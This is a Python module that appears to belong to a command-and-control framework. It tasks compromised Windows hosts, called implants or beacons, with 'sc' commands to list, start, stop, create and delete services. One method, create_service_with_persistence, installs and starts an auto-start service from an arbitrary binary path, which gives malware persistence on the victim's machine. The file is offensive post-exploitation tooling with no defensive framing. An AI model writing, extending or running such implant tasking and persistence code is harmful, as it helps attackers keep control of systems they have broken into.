"""
Service Manager — Windows service management
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ServiceManager:
    """
    Windows service management module
    
    Methods:
    - List services
    - Start services
    - Stop services
    - Create services
    - Delete services
    - Query services
    """
    
    @staticmethod
    def list_services(implant_id: str) -> Optional[int]:
        """
        List all services
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "sc query")
    
    @staticmethod
    def list_services_state(implant_id: str, state: str = "running") -> Optional[int]:
        """
        List services by state
        
        Args:
            implant_id: Beacon ID
            state: Service state (running, stopped, paused)
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"sc query state= {state}")
    
    @staticmethod
    def query_service(implant_id: str, service_name: str) -> Optional[int]:
        """
        Query a specific service
        
        Args:
            implant_id: Beacon ID
            service_name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"sc query {service_name}")
    
    @staticmethod
    def start_service(implant_id: str, service_name: str) -> Optional[int]:
        """
        Start a service
        
        Args:
            implant_id: Beacon ID
            service_name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"sc start {service_name}")
    
    @staticmethod
    def stop_service(implant_id: str, service_name: str) -> Optional[int]:
        """
        Stop a service
        
        Args:
            implant_id: Beacon ID
            service_name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"sc stop {service_name}")
    
    @staticmethod
    def create_service(implant_id: str, name: str, path: str, display: str = "") -> Optional[int]:
        """
        Create a new service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            path: Service binary path
            display: Display name
            
        Returns:
            Task ID or None
        """
        if display:
            return manager.add_task(
                implant_id,
                f'sc create "{name}" binPath= "{path}" displayName= "{display}" start= auto'
            )
        else:
            return manager.add_task(
                implant_id,
                f'sc create "{name}" binPath= "{path}" start= auto'
            )
    
    @staticmethod
    def delete_service(implant_id: str, service_name: str) -> Optional[int]:
        """
        Delete a service
        
        Args:
            implant_id: Beacon ID
            service_name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"sc delete {service_name}")
    
    @staticmethod
    def create_service_with_persistence(implant_id: str, name: str, path: str) -> Dict[str, Any]:
        """
        Create a service for persistence
        
        Args:
            implant_id: Beacon ID
            name: Service name
            path: Service binary path
            
        Returns:
            Status dictionary
        """
        results = {}
        results["create"] = ServiceManager.create_service(implant_id, name, path)
        time.sleep(1)
        results["start"] = ServiceManager.start_service(implant_id, name)
        time.sleep(1)
        results["query"] = ServiceManager.query_service(implant_id, name)
        return results
